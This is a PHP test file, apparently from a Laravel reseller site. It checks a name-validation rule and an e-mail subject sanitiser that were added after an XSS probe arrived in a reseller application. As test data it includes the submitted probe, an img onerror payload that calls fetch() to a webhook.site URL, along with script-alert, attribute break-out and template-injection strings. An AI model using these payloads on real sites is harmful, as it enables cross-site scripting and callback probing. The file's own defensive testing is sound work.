<?php

/**
 * Name fields, after one arrived holding an XSS probe.
 *
 * The submission that prompted this put
 * `<img src=x onerror="fetch('https://webhook.site/…')">` in a reseller
 * application's name. Blade escaped it everywhere it was shown, so nothing
 * ran -- but it reached an admin inbox as our own subject line, with the
 * payload's URL linkified by the mail client, and it sat in the admin tables
 * looking like markup. `max:100` was the only thing that had ever checked it.
 *
 * Two halves: what may arrive (the rule) and what may leave (the subject).
 */

use App\Mail\AdminResellerApplicationMail;
use App\Models\ResellerApplication;
use App\Models\SiteSetting;
use App\Models\User;
use App\Rules\PersonName;

const PROBE = '<img src=x onerror="fetch(\'https://webhook.site/f7bae6b0-5de7-4223-b70f-c520bb3d18c3\')">';

/** Run the rule and return the failure message, or null if it passed. */
function nameRuleFailure(string $value): ?string
{
    $message = null;

    (new PersonName)->validate('name', $value, function (string $m) use (&$message) {
        $message = $m;
    });

    return $message;
}

describe('a name field', function () {
    it('accepts the names real customers have', function (string $name) {
        expect(nameRuleFailure($name))->toBeNull();
    })->with([
        'Mehedi Hasan Ahad',
        'Md. Rahim Uddin',
        'রহিম উদ্দিন',
        'মেহেদী হাসান আহাদ',
        "O'Brien",
        'Jean-Luc Picard',
        'José García',
        'Nguyễn Thị Hoa',
        'Smith, Jr',
        'Md. Abdullah Al Noman',
    ]);

    it('refuses a value shaped like a hostname, which the shape alone allows', function (string $value) {
        // All letters, spaces and a full stop -- indistinguishable from
        // "Md. Rahim" by character set. What separates them is where the dot
        // sits: an abbreviation ends with one, a hostname has one in the middle.
        expect(nameRuleFailure($value))->not->toBeNull();
    })->with(['evil.example', 'webhook.site', 'go to evil.example now', 'a.b']);

    it('refuses the probe that was actually submitted', function () {
        expect(nameRuleFailure(PROBE))->not->toBeNull();
    });

    it('refuses markup and addresses generally', function (string $value) {
        expect(nameRuleFailure($value))->not->toBeNull();
    })->with([
        '<script>alert(1)</script>',
        'https://evil.example',
        'Click here http://x.co',
        'name" onmouseover=alert(1) x="',
        '{{7*7}}',
        'admin@example.com',
    ]);

    it('says web address when it sees one, and real name otherwise', function () {
        expect(nameRuleFailure(PROBE))->toContain('web address');
        expect(nameRuleFailure('Rahim#42'))->toContain('real name');
    });

    it('leaves an empty value to the required rule', function () {
        expect(nameRuleFailure(''))->toBeNull();
    });
});

describe('a name on its way into a mail subject', function () {
    /*
     * The rule governs what arrives from here on. Rows written before it
     * existed still hold whatever was submitted -- including this one.
     */
    it('is replaced outright when the row predates the rule', function () {
        // Not merely filtered: stripping the brackets left
        // "imgsrcxonerrorfetchhttpswebhook.site", which is no longer markup
        // but is still a domain a mail client will linkify -- which was the
        // whole point of sending it.
        expect(PersonName::forSubject(PROBE))->toBe('an applicant');
    });

    it('reports nothing rather than a mangled remnant of a payload', function () {
        foreach (['<b>x</b>', 'go to evil.example now', 'a@b.com'] as $hostile) {
            expect(PersonName::forSubject($hostile))->toBe('an applicant');
        }
    });

    it('leaves an ordinary name readable', function () {
        expect(PersonName::forSubject('Md. Rahim Uddin'))->toBe('Md. Rahim Uddin');
        expect(PersonName::forSubject('রহিম উদ্দিন'))->toBe('রহিম উদ্দিন');
    });

    it('falls back rather than producing a subject ending in nothing', function () {
        expect(PersonName::forSubject('<<<>>>'))->toBe('an applicant');
        expect(PersonName::forSubject(null))->toBe('an applicant');
    });

    it('does not let one field run away with the whole subject line', function () {
        expect(mb_strlen(PersonName::forSubject(str_repeat('a', 500))))->toBeLessThanOrEqual(61);
    });

    it('keeps the real admin e-mail subject clean', function () {
        $application = ResellerApplication::create([
            'application_number' => 'RSL2026-419883',
            'name'               => PROBE,
            'email'              => 'probe@example.com',
            'phone'              => '+8801712345678',
            'whatsapp_number'    => '+8801712345678',
            'selling_platform'   => 'facebook_page',
            'gift_card_types'    => ['Steam Gift Card'],
            'status'             => 'pending',
        ]);

        $subject = (new AdminResellerApplicationMail($application))->envelope()->subject;

        expect($subject)
            ->toContain('RSL2026-419883')
            ->not->toContain('<img')
            ->not->toContain('webhook.site');
    });
});

describe('the forms that take a name', function () {
    it('refuses the probe on a reseller application', function () {
        SiteSetting::set('reseller_program_enabled', '1');

        $this->post('/reseller', [
            'name'             => PROBE,
            'email'            => 'probe@example.com',
            'phone'            => '01712345678',
            'whatsapp_number'  => '01812345678',
            'selling_platform' => 'facebook_page',
            'gift_card_types'  => ['steam'],
        ])->assertSessionHasErrors('name');

        expect(ResellerApplication::count())->toBe(0);
    });

    it('refuses it at sign-up', function () {
        $this->post('/register', [
            'name'                  => PROBE,
            'email'                 => 'probe@gmail.com',
            'password'              => 'Str0ng!Passw0rd',
            'password_confirmation' => 'Str0ng!Passw0rd',
        ])->assertSessionHasErrors('name');

        expect(User::count())->toBe(0);
    });

    it('refuses it on the profile form', function () {
        $user = User::factory()->create(['name' => 'Rahim', 'email' => 'rahim@gmail.com']);

        $this->actingAs($user)
            ->patch('/profile', ['name' => PROBE, 'email' => 'rahim@gmail.com'])
            ->assertSessionHasErrors('name');

        expect($user->fresh()->name)->toBe('Rahim');
    });

    it('still accepts an ordinary application', function () {
        SiteSetting::set('reseller_program_enabled', '1');

        $this->post('/reseller', [
            'name'             => 'Md. Rahim Uddin',
            'email'            => 'rahim@gmail.com',
            'phone'            => '01712345678',
            'whatsapp_number'  => '01812345678',
            'selling_platform' => 'facebook_page',
            'gift_card_types'  => ['steam'],
        ])->assertSessionHasNoErrors();

        expect(ResellerApplication::count())->toBe(1);
    });

    it('refuses the throwaway domain the probe came from', function () {
        SiteSetting::set('reseller_program_enabled', '1');

        $this->post('/reseller', [
            'name'             => 'Rahim Uddin',
            'email'            => 'resellerprobe1797340853621@mailtest.cc',
            'phone'            => '01712345678',
            'whatsapp_number'  => '01812345678',
            'selling_platform' => 'facebook_page',
            'gift_card_types'  => ['steam'],
        ])->assertSessionHasErrors('email');

        expect(ResellerApplication::count())->toBe(0);
    });
});
